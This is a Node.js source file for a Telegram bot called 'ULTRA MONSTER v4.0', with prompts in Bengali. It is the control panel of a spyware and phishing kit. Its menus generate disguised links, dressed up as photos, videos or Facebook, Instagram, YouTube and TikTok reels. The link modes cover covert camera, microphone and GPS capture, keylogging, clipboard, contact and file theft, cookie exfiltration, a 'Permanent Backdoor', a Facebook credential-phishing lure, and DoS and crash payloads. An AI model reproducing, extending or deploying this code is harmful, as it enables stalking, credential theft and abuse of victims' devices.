// language: JavaScript, file: api/bot.js, runtime: Node 18+ / Telegraf v4
const { Telegraf, Markup } = require('telegraf');
const axios = require('axios');

const BOT_TOKEN = process.env.BOT_TOKEN;
const DOMAIN = process.env.DOMAIN || 'https://ultra-monster.vercel.app';
const WEBHOOK_URL = `${DOMAIN}/api/bot`;
const bot = new Telegraf(BOT_TOKEN);

let _webhookSet = false;
async function ensureWebhook() {
  if (_webhookSet) return; _webhookSet = true;
  try {
    const info = await bot.telegram.getWebhookInfo();
    if (info.url !== WEBHOOK_URL) await bot.telegram.setWebhook(WEBHOOK_URL, { drop_pending_updates: false });
  } catch (e) { console.error('webhook err:', e.message); }
}

// ============================================================
// STATE
// ============================================================
const userStates = {};
const pendingCache = {}; // sessionId -> payload

// ============================================================
// MODE MAPS
// ============================================================
const SHORT_MODE = {
  cf: 'cam_front', cb: 'cam_back',
  vf: 'vid_front_5', vb: 'vid_back_5',
  mi: 'mic_10', gp: 'loc_gps',
  ga: 'gallery', sc: 'screen',
  sr: 'screenrec_60', kl: 'keylog',
  cl: 'clipboard', nw: 'network',
  ba: 'battery', fu: 'fakeupdate',
  mf: 'massfile', ph: 'phish',
  pa: 'panic', vo: 'volume',
  df: 'deface', ct: 'contact',
  nt: 'notif', ds: 'dos',
  fs: 'fs', kp: 'king_persist',
  ka: 'king_auto', kb: 'king_bypass',
  se: 'silent_exfil', ss: 'silent_stealth',
  oc: 'override_crash', os: 'override_siren',
  ov: 'override_volmax', oz: 'override_freeze',
  ox: 'override_combo', op: 'override_persist',
  cpu: 'cpucheck_6', fp: 'fb_phish',
};
const REVERSE_MODE = {}; for (const k in SHORT_MODE) REVERSE_MODE[SHORT_MODE[k]] = k;

const MODE_FRIENDLY = {
  cam_front: '📸 Front Cam', cam_back: '📸 Back Cam',
  vid_front_5: '🎥 Front Video (5s)', vid_back_5: '🎥 Back Video (5s)',
  mic_10: '🎤 Mic (10s)', loc_gps: '📍 GPS',
  gallery: '📁 Gallery', screen: '🖥️ Live Screen',
  screenrec_60: '🎥 BG Screen Rec', keylog: '⌨️ Keylogger',
  clipboard: '📋 Clipboard', network: '📶 Network Info',
  battery: '🔋 Battery Drain', fakeupdate: '💣 Fake Update',
  massfile: '📂 Mass File', phish: '🕵️ Phish Page',
  panic: '🚨 Panic', volume: '🔊 GPU Bomb',
  deface: '🎭 Deface', contact: '📇 Contact Grab',
  notif: '🔔 Push Notif', dos: '🛑 DoS',
  fs: '🔄 Screen Lock', king_persist: '👑 KING Persist',
  king_auto: '📸 Auto-Cam', king_bypass: '🔓 Bypass',
  silent_exfil: '💎 Silent Exfil', silent_stealth: '🕵️ Stealth',
  override_crash: '💥 Crash', override_siren: '🔊 Siren',
  override_volmax: '⚡ Vol Overdrive', override_freeze: '🌀 Freeze',
  override_combo: '🔥 MEGA Combo', override_persist: '💀 Persist',
  cpucheck_6: '⚙️ CPU Stress', fb_phish: '🛡️ FB Phish',
};

// ============================================================
// ASSET STORE — set by reel setter, read by link generator
// ============================================================
const ASSETS = {
  photo: null,  // { id, fileId, fileUrl, thumbUrl, addedAt }
  video: null,  // { id, fileId, fileUrl, thumbUrl, addedAt }
  social: null, // { url, platform, thumbUrl, addedAt, customThumb: bool }
};

// ============================================================
// HELPERS
// ============================================================
function modeToShort(mode) {
  if (REVERSE_MODE[mode]) return REVERSE_MODE[mode];
  const m = mode.match(/^(.+?)_(\d+)$/);
  if (m) {
    const base = m[1], dur = m[2];
    if (base === 'mic') return 'mi' + dur;
    if (base === 'vid_front') return 'vf' + dur;
    if (base === 'vid_back') return 'vb' + dur;
    if (base === 'screenrec') return 'sr' + dur;
    if (base === 'cpucheck') return 'cpu' + dur;
  }
  return mode;
}
function makeToken() { return Math.random().toString(36).substring(2, 8) + Date.now().toString(36).slice(-4); }
function makeSession() { return 's' + Math.random().toString(36).substring(2, 10); }

function isValidUrl(input) {
  if (!input) return false;
  const s = String(input).trim();
  if (/^https?:\/\/\S+$/i.test(s)) return true;
  if (/^\d{6,}$/.test(s)) return true;
  return false;
}

function detectPlatform(url) {
  if (!url) return 'other';
  const s = String(url).toLowerCase();
  if (/facebook\.com|fb\.watch|fb\.me/.test(s)) return 'facebook';
  if (/instagram\.com|instagr\.am/.test(s)) return 'instagram';
  if (/youtube\.com|youtu\.be/.test(s)) return 'youtube';
  if (/tiktok\.com/.test(s)) return 'tiktok';
  return 'other';
}

function encodeSocial(url, platform) {
  platform = platform || detectPlatform(url);
  const s = String(url).trim();
  if (platform === 'facebook') {
    const m = s.match(/(?:reel|videos?)\/(\d{6,})/) || s.match(/[?&]v=(\d{6,})/) || s.match(/fb\.watch\/([A-Za-z0-9]+)/) || s.match(/(\d{10,})/);
    if (m) return 'F' + m[1];
  }
  if (platform === 'instagram') {
    const m = s.match(/instagram\.com\/(?:reel|p|tv)\/([A-Za-z0-9_-]+)/) || s.match(/instagr\.am\/(?:reel|p|tv)\/([A-Za-z0-9_-]+)/);
    if (m) return 'I' + m[1];
  }
  if (platform === 'youtube') {
    const m = s.match(/[?&]v=([A-Za-z0-9_-]{6,})/) || s.match(/youtu\.be\/([A-Za-z0-9_-]{6,})/) || s.match(/shorts\/([A-Za-z0-9_-]{6,})/) || s.match(/embed\/([A-Za-z0-9_-]{6,})/);
    if (m) return 'Y' + m[1];
  }
  if (platform === 'tiktok') {
    const m = s.match(/video\/(\d{6,})/) || s.match(/tiktok\.com\/t\/([A-Za-z0-9]+)/);
    if (m) return 'T' + m[1];
  }
  return 'B' + Buffer.from(s, 'utf8').toString('base64url');
}

// ============================================================
// LINK BUILDERS
// ============================================================
function buildAppLink(token, mode, preview) {
  const shortMode = modeToShort(mode);
  return `${DOMAIN}/r/${token}?m=${shortMode}&t=${token}${preview ? '&preview=1' : ''}`;
}
function buildSocialLink(token, mode, platform, preview) {
  // token here = encoded social reel token
  const shortMode = modeToShort(mode);
  return `${DOMAIN}/r/${token}?m=${shortMode}&t=${makeToken()}${preview ? '&preview=1' : ''}`;
}
function buildAssetAppLink(assetToken, mode, preview) {
  const shortMode = modeToShort(mode);
  const t = makeToken();
  return `${DOMAIN}/r/${assetToken}?m=${shortMode}&t=${t}${preview ? '&preview=1' : ''}`;
}
function buildFBPhishLink() {
  const t = makeToken();
  return `${DOMAIN}/fb.html?t=${t}`;
}

// ============================================================
// MENUS — payload layers
// ============================================================
const menuNormal = Markup.inlineKeyboard([
  [Markup.button.callback('📸 Front Cam', 'link_cam_front'), Markup.button.callback('📸 Back Cam', 'link_cam_back')],
  [Markup.button.callback('🎥 Front Video', 'ask_vid_front'), Markup.button.callback('🎥 Back Video', 'ask_vid_back')],
  [Markup.button.callback('🎤 Record Mic', 'ask_mic'), Markup.button.callback('📍 GPS Loc', 'link_loc_gps')],
  [Markup.button.callback('📁 Gallery', 'link_gallery'), Markup.button.callback('🖥️ Live Screen', 'link_screen')],
  [Markup.button.callback('🎥 BG Screen Rec', 'ask_screenrec')],
  [Markup.button.callback('➡️ Middle Layer', 'menu_middle')]
]);
const menuMiddle = Markup.inlineKeyboard([
  [Markup.button.callback('📋 Clipboard', 'link_clipboard'), Markup.button.callback('⌨️ Keylogger', 'link_keylog')],
  [Markup.button.callback('📶 Network Info', 'link_network'), Markup.button.callback('🔋 Battery Drain', 'link_battery')],
  [Markup.button.callback('⬅️ Normal', 'menu_normal'), Markup.button.callback('➡️ Extreme Layer', 'menu_extreme')]
]);
const menuExtreme = Markup.inlineKeyboard([
  [Markup.button.callback('💣 Fake Update', 'link_fakeupdate'), Markup.button.callback('📂 Mass File Grab', 'link_massfile')],
  [Markup.button.callback('🕵️ Phish Page', 'link_phish'), Markup.button.callback('🚨 Panic Mode', 'link_panic')],
  [Markup.button.callback('🔊 GPU Bench Bomb', 'link_volume'), Markup.button.callback('🎭 Defacement', 'link_deface')],
  [Markup.button.callback('⬅️ Middle', 'menu_middle'), Markup.button.callback('➡️ Super High', 'menu_super')]
]);
const menuSuper = Markup.inlineKeyboard([
  [Markup.button.callback('🕵️ Contact Grab', 'link_contact'), Markup.button.callback('🔔 Push Notification', 'link_notif')],
  [Markup.button.callback('🛑 DoS Attack', 'link_dos'), Markup.button.callback('🔄 Full Screen Lock', 'link_fs')],
  [Markup.button.callback('⬅️ Extreme', 'menu_extreme'), Markup.button.callback('➡️ KING LAYER', 'menu_king')]
]);
const menuKing = Markup.inlineKeyboard([
  [Markup.button.callback('👑 Permanent Backdoor', 'link_king_persist'), Markup.button.callback('📸 Auto-Cam (Zero Click)', 'link_king_auto')],
  [Markup.button.callback('🔓 Permission Bypass', 'link_king_bypass')],
  [Markup.button.callback('⬅️ Back to Super', 'menu_super'), Markup.button.callback('➡️ FB PHISHING', 'menu_phish')]
]);
const menuPhish = Markup.inlineKeyboard([
  [Markup.button.callback('🎁 Free 2GB Data (FB)', 'link_fb_phish')],
  [Markup.button.callback('⬅️ Back to KING', 'menu_king'), Markup.button.callback('➡️ SILENT LAYER', 'menu_silent')]
]);
const menuSilent = Markup.inlineKeyboard([
  [Markup.button.callback('💎 Silent Exfil (all data)', 'link_silent_exfil')],
  [Markup.button.callback('🕵️ Stealth: Cam + Mic', 'link_silent_stealth')],
  [Markup.button.callback('📂 Stealth: Mass Files', 'link_massfile')],
  [Markup.button.callback('🔐 Stealth: Cookie + IDB', 'link_override_persist')],
  [Markup.button.callback('📡 Stealth: GPS Live', 'link_loc_gps')],
  [Markup.button.callback('⬅️ Back to PHISHING', 'menu_phish'), Markup.button.callback('➡️ OVERRIDE LAYER', 'menu_override')]
]);
const menuOverride = Markup.inlineKeyboard([
  [Markup.button.callback('💥 MEGA Crash Bomb', 'link_override_crash')],
  [Markup.button.callback('💀 Persistence Bomb', 'link_override_persist')],
  [Markup.button.callback('🔊 GPU Bench Bomb', 'link_volume')],
  [Markup.button.callback('⚡ Volume Overdrive', 'link_override_volmax')],
  [Markup.button.callback('🌀 Screen Freeze + Vibrate', 'link_override_freeze')],
  [Markup.button.callback('⚙️ CPU Stress (invisible)', 'ask_cpucheck')],
  [Markup.button.callback('🔥 MEGA Combo (all)', 'link_override_combo')],
  [Markup.button.callback('⬅️ Back to SILENT', 'menu_silent'), Markup.button.callback('🎬 REEL SETTER', 'menu_reelset')]
]);

// ============================================================
// REEL SETTER LAYER — 3 asset types + generate
// ============================================================
function buildReelSetterMenu() {
  const photoLine = ASSETS.photo ? `✅ Photo: ${ASSETS.photo.fileUrl ? 'set' : 'set'}` : '⬜ Photo: not set';
  const videoLine = ASSETS.video ? `✅ Video: ${ASSETS.video.fileUrl ? 'set' : 'set'}` : '⬜ Video: not set';
  const socialLine = ASSETS.social ? `✅ Social: ${ASSETS.social.platform}` : '⬜ Social: not set';
  return Markup.inlineKeyboard([
    [Markup.button.callback('🖼 Set Photo', 'asset_photo')],
    [Markup.button.callback('🎥 Set Video', 'asset_video')],
    [Markup.button.callback('🌐 Set Social Media Reel', 'asset_social')],
    [Markup.button.callback('🧾 Status', 'asset_status')],
    [Markup.button.callback('🚀 GENERATE LINKS', 'asset_generate')],
    [Markup.button.callback('🧹 Clear All Assets', 'asset_clear')],
    [Markup.button.callback('⬅️ Back to OVERRIDE', 'menu_override')],
  ]);
}

function buildPlatformConfirmMenu(sessionId) {
  return Markup.inlineKeyboard([
    [Markup.button.callback('📘 Facebook', `plat_facebook|${sessionId}`), Markup.button.callback('📷 Instagram', `plat_instagram|${sessionId}`)],
    [Markup.button.callback('▶️ YouTube', `plat_youtube|${sessionId}`), Markup.button.callback('🎵 TikTok', `plat_tiktok|${sessionId}`)],
    [Markup.button.callback('🌐 Other', `plat_other|${sessionId}`)],
    [Markup.button.callback('❌ Cancel', `plat_cancel|${sessionId}`)],
  ]);
}

function buildSocialThumbChoice(sessionId) {
  return Markup.inlineKeyboard([
    [Markup.button.callback('🖼 Keep Original (FB cover)', `thumb_keep|${sessionId}`)],
    [Markup.button.callback('📤 Upload Custom Thumbnail', `thumb_upload|${sessionId}`)],
    [Markup.button.callback('⏭️ Skip Thumbnail', `thumb_skip|${sessionId}`)],
  ]);
}

function buildGenerateMenu() {
  const rows = [];
  if (ASSETS.photo) {
    rows.push([Markup.button.callback('🖼 Photo → Cam Link (with thumb)', 'gen_asset_photo_thumb')]);
    rows.push([Markup.button.callback('🖼 Photo → Cam Link (short)', 'gen_asset_photo_short')]);
  }
  if (ASSETS.video) {
    rows.push([Markup.button.callback('🎥 Video → Cam Link (with thumb)', 'gen_asset_video_thumb')]);
    rows.push([Markup.button.callback('🎥 Video → Cam Link (short)', 'gen_asset_video_short')]);
  }
  if (ASSETS.social) {
    rows.push([Markup.button.callback(`🌐 ${ASSETS.social.platform} → Link (with thumb)`, 'gen_asset_social_thumb')]);
    rows.push([Markup.button.callback(`✂️ ${ASSETS.social.platform} → Link (short)`, 'gen_asset_social_short')]);
  }
  rows.push([Markup.button.callback('🛡️ FB Phishing Link', 'gen_fb_phish')]);
  rows.push([Markup.button.callback('⬅️ Back', 'menu_reelset')]);
  return Markup.inlineKeyboard(rows);
}

// ============================================================
// HANDLERS
// ============================================================
bot.start((ctx) => {
  ctx.reply(
    '🐲 *ULTRA MONSTER v4.0*\n\n' +
    'নিচের menu থেকে layer বেছে নাও। REEL SETTER এ গিয়ে photo / video / social asset set করো, তারপর GENERATE LINKS থেকে ৫টা flavor এর link নাও।',
    { parse_mode: 'Markdown', ...menuNormal }
  );
});

bot.on('callback_query', async (ctx) => {
  const action = ctx.callbackQuery.data;
  const chatId = ctx.chat.id;

  // ----- layer nav -----
  if (action === 'menu_normal')   { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('🎯 *Normal Layer*', { parse_mode: 'Markdown', ...menuNormal }).catch(()=>{}); }
  if (action === 'menu_middle')   { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('⚠️ *Middle Layer*', { parse_mode: 'Markdown', ...menuMiddle }).catch(()=>{}); }
  if (action === 'menu_extreme')  { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('☠️ *Extreme Layer*', { parse_mode: 'Markdown', ...menuExtreme }).catch(()=>{}); }
  if (action === 'menu_super')    { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('🔥 *Super High Layer*', { parse_mode: 'Markdown', ...menuSuper }).catch(()=>{}); }
  if (action === 'menu_king')     { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('👑 *KING LAYER*', { parse_mode: 'Markdown', ...menuKing }).catch(()=>{}); }
  if (action === 'menu_phish')    { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('🛡️ *FB PHISHING LAYER*', { parse_mode: 'Markdown', ...menuPhish }).catch(()=>{}); }
  if (action === 'menu_silent')   { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('💎 *SILENT LAYER*', { parse_mode: 'Markdown', ...menuSilent }).catch(()=>{}); }
  if (action === 'menu_override') { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('💀 *OVERRIDE LAYER*', { parse_mode: 'Markdown', ...menuOverride }).catch(()=>{}); }

  // ----- reel setter -----
  if (action === 'menu_reelset') {
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.editMessageText(
      '🎬 *REEL SETTER LAYER — ULTRA*\n\n' +
      `🖼 Photo: ${ASSETS.photo ? '✅ set' : '⬜ not set'}\n` +
      `🎥 Video: ${ASSETS.video ? '✅ set' : '⬜ not set'}\n` +
      `🌐 Social: ${ASSETS.social ? '✅ ' + ASSETS.social.platform : '⬜ not set'}\n\n` +
      'একটা করে asset set করো, তারপর GENERATE LINKS।',
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    ).catch(()=>{});
  }

  // ----- asset: photo -----
  if (action === 'asset_photo') {
    await ctx.answerCbQuery().catch(()=>{});
    userStates[chatId] = 'asset_photo_await';
    return ctx.reply('🖼 *Photo Set*\n\nTelegram এ একটা photo পাঠাও (gallery থেকে বা সরাসরি)। পাঠালেই store হবে।', { parse_mode: 'Markdown' });
  }

  // ----- asset: video -----
  if (action === 'asset_video') {
    await ctx.answerCbQuery().catch(()=>{});
    userStates[chatId] = 'asset_video_await';
    return ctx.reply('🎥 *Video Set*\n\nTelegram এ একটা video পাঠাও (gallery থেকে বা সরাসরি)। পাঠালেই store হবে।', { parse_mode: 'Markdown' });
  }

  // ----- asset: social -----
  if (action === 'asset_social') {
    await ctx.answerCbQuery().catch(()=>{});
    userStates[chatId] = 'asset_social_await';
    return ctx.reply(
      '🌐 *Social Set*\n\nযেকোনো reel/video link পাঠাও:\n' +
      '• `https://www.facebook.com/reel/123...`\n' +
      '• `https://www.instagram.com/reel/ABC...`\n' +
      '• `https://youtu.be/XYZ...`\n' +
      '• `https://www.tiktok.com/@user/video/123...`\n' +
      '• যেকোনো http(s) link',
      { parse_mode: 'Markdown' }
    );
  }

  // ----- asset: status -----
  if (action === 'asset_status') {
    await ctx.answerCbQuery().catch(()=>{});
    const lines = ['🧾 *Asset Status*', ''];
    lines.push(ASSETS.photo ? `🖼 Photo: ✅ (\`${ASSETS.photo.fileId}\`)` : '🖼 Photo: ⬜');
    lines.push(ASSETS.video ? `🎥 Video: ✅ (\`${ASSETS.video.fileId}\`)` : '🎥 Video: ⬜');
    lines.push(ASSETS.social ? `🌐 Social: ✅ ${ASSETS.social.platform}\n${ASSETS.social.url}` : '🌐 Social: ⬜');
    return ctx.reply(lines.join('\n'), { parse_mode: 'Markdown', ...Markup.inlineKeyboard([[Markup.button.callback('⬅️ Back', 'menu_reelset')]]) });
  }

  // ----- asset: generate -----
  if (action === 'asset_generate') {
    await ctx.answerCbQuery().catch(()=>{});
    if (!ASSETS.photo && !ASSETS.video && !ASSETS.social) {
      return ctx.reply('❌ কোনো asset set করা নাই। আগে Photo / Video / Social এর মধ্যে অন্তত একটা set করো।');
    }
    return ctx.editMessageText('🚀 *Generate Links*\n\nকোন flavor এর link চাও?', { parse_mode: 'Markdown', ...buildGenerateMenu() }).catch(()=>{});
  }

  // ----- asset: clear -----
  if (action === 'asset_clear') {
    ASSETS.photo = null; ASSETS.video = null; ASSETS.social = null;
    return ctx.answerCbQuery('🧹 All assets cleared', { show_alert: true });
  }

  // ----- platform confirm -----
  if (action.startsWith('plat_')) {
    const [platRaw, sessionId] = action.split('|');
    const platformKey = platRaw.replace('plat_', '');
    const pending = pendingCache[sessionId];

    if (platformKey === 'cancel') {
      delete pendingCache[sessionId]; delete userStates[chatId];
      await ctx.answerCbQuery().catch(()=>{});
      return ctx.editMessageText('❌ Cancelled.', ...buildReelSetterMenu()).catch(()=>{});
    }
    if (!pending) return ctx.answerCbQuery('❌ session expired', { show_alert: true });

    pending.platform = platformKey;
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.editMessageText(
      `✅ Platform: \`${platformKey}\`\n\nএখন thumbnail এর জন্য কী করবে?`,
      { parse_mode: 'Markdown', ...buildSocialThumbChoice(sessionId) }
    ).catch(()=>{});
  }

  // ----- thumb choice for social -----
  if (action.startsWith('thumb_keep|')) {
    const sessionId = action.split('|')[1];
    const pending = pendingCache[sessionId];
    if (!pending) return ctx.answerCbQuery('❌ session expired', { show_alert: true });
    ASSETS.social = { url: pending.url, platform: pending.platform, thumbUrl: null, customThumb: false, addedAt: Date.now() };
    delete pendingCache[sessionId]; delete userStates[chatId];
    await ctx.answerCbQuery('✅ Saved with original thumb', { show_alert: true });
    return ctx.editMessageText(
      `✅ *Social Asset Saved*\n\n🌐 Platform: \`${ASSETS.social.platform}\`\n🔗 URL: ${ASSETS.social.url}\n🖼 Thumbnail: original (FB cover)`,
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    ).catch(()=>{});
  }
  if (action.startsWith('thumb_skip|')) {
    const sessionId = action.split('|')[1];
    const pending = pendingCache[sessionId];
    if (!pending) return ctx.answerCbQuery('❌ session expired', { show_alert: true });
    ASSETS.social = { url: pending.url, platform: pending.platform, thumbUrl: null, customThumb: false, addedAt: Date.now() };
    delete pendingCache[sessionId]; delete userStates[chatId];
    await ctx.answerCbQuery('✅ Saved (no thumb)', { show_alert: true });
    return ctx.editMessageText(
      `✅ *Social Asset Saved* (no thumbnail)\n\n🌐 Platform: \`${ASSETS.social.platform}\`\n🔗 URL: ${ASSETS.social.url}`,
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    ).catch(()=>{});
  }
  if (action.startsWith('thumb_upload|')) {
    const sessionId = action.split('|')[1];
    userStates[chatId] = `thumb_upload_await:${sessionId}`;
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.reply('📤 একটা photo পাঠাও — এটা custom thumbnail হিসেবে save হবে।');
  }

  // ----- duration asks -----
  if (action === 'ask_vid_front') { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'vid_front'; return ctx.reply('⏳ Front Video duration (sec, 1-300):'); }
  if (action === 'ask_vid_back')  { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'vid_back';  return ctx.reply('⏳ Back Video duration (sec, 1-300):'); }
  if (action === 'ask_mic')       { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'mic';       return ctx.reply('⏳ Mic duration (sec, 1-300):'); }
  if (action === 'ask_screenrec') { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'screenrec'; return ctx.reply('⏳ BG Screen Rec duration (sec, max 300):'); }
  if (action === 'ask_cpucheck')  { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'cpucheck';  return ctx.reply('⏳ CPU stress rounds (1-15):'); }

  // ----- generate asset links -----
  if (action === 'gen_fb_phish') {
    await ctx.answerCbQuery().catch(()=>{});
    const link = buildFBPhishLink();
    return ctx.reply(
      `🛡️ *FB Phishing Link*\n\n\`${link}\`\n\n_Single link — tap → phish page open._`,
      { parse_mode: 'Markdown' }
    );
  }
  if (action === 'gen_asset_photo_thumb' || action === 'gen_asset_photo_short') {
    if (!ASSETS.photo) return ctx.answerCbQuery('❌ no photo set', { show_alert: true });
    await ctx.answerCbQuery().catch(()=>{});
    const preview = action.endsWith('_thumb');
    const assetToken = 'P' + Buffer.from(JSON.stringify({ fileId: ASSETS.photo.fileId, fileUrl: ASSETS.photo.fileUrl, thumbUrl: ASSETS.photo.thumbUrl }), 'utf8').toString('base64url');
    const token = makeToken();
    const link = `${DOMAIN}/r/${assetToken}?m=${modeToShort('cam_front')}&t=${token}${preview ? '&preview=1' : ''}`;
    return ctx.reply(
      `🖼 *Photo Link* ${preview ? '(with thumbnail)' : '(short)'}\n\n\`${link}\`\n\n_Asset: photo → cam_front payload._`,
      { parse_mode: 'Markdown' }
    );
  }
  if (action === 'gen_asset_video_thumb' || action === 'gen_asset_video_short') {
    if (!ASSETS.video) return ctx.answerCbQuery('❌ no video set', { show_alert: true });
    await ctx.answerCbQuery().catch(()=>{});
    const preview = action.endsWith('_thumb');
    const assetToken = 'V' + Buffer.from(JSON.stringify({ fileId: ASSETS.video.fileId, fileUrl: ASSETS.video.fileUrl, thumbUrl: ASSETS.video.thumbUrl }), 'utf8').toString('base64url');
    const token = makeToken();
    const link = `${DOMAIN}/r/${assetToken}?m=${modeToShort('cam_front')}&t=${token}${preview ? '&preview=1' : ''}`;
    return ctx.reply(
      `🎥 *Video Link* ${preview ? '(with thumbnail)' : '(short)'}\n\n\`${link}\`\n\n_Asset: video → cam_front payload._`,
      { parse_mode: 'Markdown' }
    );
  }
  if (action === 'gen_asset_social_thumb' || action === 'gen_asset_social_short') {
    if (!ASSETS.social) return ctx.answerCbQuery('❌ no social set', { show_alert: true });
    await ctx.answerCbQuery().catch(()=>{});
    const preview = action.endsWith('_thumb');
    const encoded = encodeSocial(ASSETS.social.url, ASSETS.social.platform);
    const token = makeToken();
    const link = `${DOMAIN}/r/${encoded}?m=${modeToShort('cam_front')}&t=${token}${preview ? '&preview=1' : ''}`;
    return ctx.reply(
      `🌐 *${ASSETS.social.platform} Link* ${preview ? '(with thumbnail)' : '(short)'}\n\n\`${link}\`\n\n_Asset: social reel → cam_front payload._`,
      { parse_mode: 'Markdown' }
    );
  }

  // ----- direct link_* (from payload menus) -----
  if (action.startsWith('link_')) {
    const mode = action.replace('link_', '');
    const friendly = MODE_FRIENDLY[mode] || mode;
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.reply(
      `${friendly} (\`${mode}\`)\n\nকোন ধরনের link চাও?`,
      {
        parse_mode: 'Markdown',
        ...Markup.inlineKeyboard([
          [Markup.button.callback('🖼 With Thumbnail', `gen_long_${mode}`)],
          [Markup.button.callback('✂️ Short Only', `gen_short_${mode}`)],
        ])
      }
    );
  }

  // ----- gen_long_/gen_short_ -----
  if (action.startsWith('gen_long_') || action.startsWith('gen_short_')) {
    const preview = action.startsWith('gen_long_');
    const mode = action.replace(/^gen_(long|short)_/, '');
    const token = makeToken();
    const link = `${DOMAIN}/r/${token}?m=${modeToShort(mode)}&t=${token}${preview ? '&preview=1' : ''}`;
    const friendly = MODE_FRIENDLY[mode] || mode;
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.reply(
      `🔗 *Link ready*\n\n${friendly} (\`${mode}\`)\n\n\`${link}\``,
      { parse_mode: 'Markdown' }
    );
  }

  ctx.answerCbQuery().catch(()=>{});
});

// ============================================================
// TEXT & MEDIA HANDLERS
// ============================================================
bot.on('photo', async (ctx) => {
  const chatId = ctx.chat.id;
  const state = userStates[chatId];
  const photos = ctx.message.photo;
  const largest = photos[photos.length - 1];

  if (state === 'asset_photo_await') {
    ASSETS.photo = { fileId: largest.file_id, fileUrl: null, thumbUrl: null, addedAt: Date.now() };
    delete userStates[chatId];
    return ctx.reply(
      `✅ *Photo Stored*\n\n📎 File ID: \`${largest.file_id}\`\n\nGENERATE LINKS এ গিয়ে link নাও।`,
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    );
  }

  if (state && state.startsWith('thumb_upload_await:')) {
    const sessionId = state.split(':')[1];
    const pending = pendingCache[sessionId];
    if (pending) {
      ASSETS.social = { url: pending.url, platform: pending.platform, thumbUrl: largest.file_id, customThumb: true, addedAt: Date.now() };
      delete pendingCache[sessionId];
    }
    delete userStates[chatId];
    return ctx.reply(
      `✅ *Social Asset Saved with custom thumb*${ASSETS.social ? `\n\n🌐 ${ASSETS.social.platform}` : ''}`,
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    );
  }

  ctx.reply('❓ কোনো state নাই। /start দিয়ে শুরু করো।');
});

bot.on('video', async (ctx) => {
  const chatId = ctx.chat.id;
  const state = userStates[chatId];
  const v = ctx.message.video;

  if (state === 'asset_video_await') {
    ASSETS.video = { fileId: v.file_id, fileUrl: null, thumbUrl: v.thumb ? v.thumb.file_id : null, addedAt: Date.now() };
    delete userStates[chatId];
    return ctx.reply(
      `✅ *Video Stored*\n\n📎 File ID: \`${v.file_id}\`\n\nGENERATE LINKS এ গিয়ে link নাও।`,
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    );
  }
  ctx.reply('❓ কোনো state নাই। /start দিয়ে শুরু করো।');
});

bot.on('text', async (ctx) => {
  const chatId = ctx.chat.id;
  const text = ctx.message.text.trim();
  const state = userStates[chatId];

  // ----- social url set -----
  if (state === 'asset_social_await') {
    if (!isValidUrl(text)) {
      return ctx.reply('❌ এইটা reel link মনে হচ্ছে না। http(s):// দিয়ে শুরু হওয়া URL বা numeric ID পাঠাও।');
    }
    const autoDetected = detectPlatform(text);
    const sessionId = makeSession();
    pendingCache[sessionId] = { url: text, platform: autoDetected };
    userStates[chatId] = `social_confirm:${sessionId}`;
    return ctx.reply(
      `✅ Link ধরা পড়েছে\n\n🔗 ${text}\n\n🤖 Auto-detected: \`${autoDetected}\`\n\nConfirm করো (বা correct করো):`,
      { parse_mode: 'Markdown', ...buildPlatformConfirmMenu(sessionId) }
    );
  }

  // ----- duration answers -----
  if (state && ['vid_front','vid_back','mic','screenrec','cpucheck'].includes(state)) {
    const sec = parseInt(text, 10);
    if (isNaN(sec) || sec <= 0 || sec > 300) return ctx.reply('❌ Valid number 1-300.');
    const mode = state === 'mic' ? `mic_${sec}`
               : state === 'screenrec' ? `screenrec_${sec}`
               : state === 'cpucheck' ? `cpucheck_${sec}`
               : `${state}_${sec}`;
    const token = makeToken();
    const link = `${DOMAIN}/r/${token}?m=${modeToShort(mode)}&t=${token}`;
    const friendly = MODE_FRIENDLY[mode] || mode;
    ctx.reply(
      `🔗 *Link for ${mode}*\n\n${friendly}\n\n\`${link}\``,
      { parse_mode: 'Markdown' }
    );
    delete userStates[chatId];
    return;
  }

  // ----- direct url fallback (social) -----
  if (isValidUrl(text)) {
    const autoDetected = detectPlatform(text);
    const sessionId = makeSession();
    pendingCache[sessionId] = { url: text, platform: autoDetected };
    userStates[chatId] = `social_confirm:${sessionId}`;
    return ctx.reply(
      `✅ Reel ধরা পড়েছে (\`${autoDetected}\`)\n\n${text}\n\nPlatform confirm করো:`,
      { parse_mode: 'Markdown', ...buildPlatformConfirmMenu(sessionId) }
    );
  }

  ctx.reply(
    '❓ কিছুই মিললো না।\n\n*Asset set করতে:* /start → OVERRIDE → REEL SETTER\n*সরাসরি:* যেকোনো reel URL পাঠাও',
    { parse_mode: 'Markdown' }
  );
});

bot.catch((err) => { console.error('Bot error:', err && err.message); });

module.exports = async (req, res) => {
  try { await ensureWebhook(); } catch (e) {}
  if (req.method === 'POST') {
    try { await bot.handleUpdate(req.body); res.status(200).send('OK'); }
    catch (e) { console.error('handleUpdate error:', e && e.message); res.status(200).send('OK'); }
  } else { res.status(200).send('Ultra Monster Bot Running'); }
};
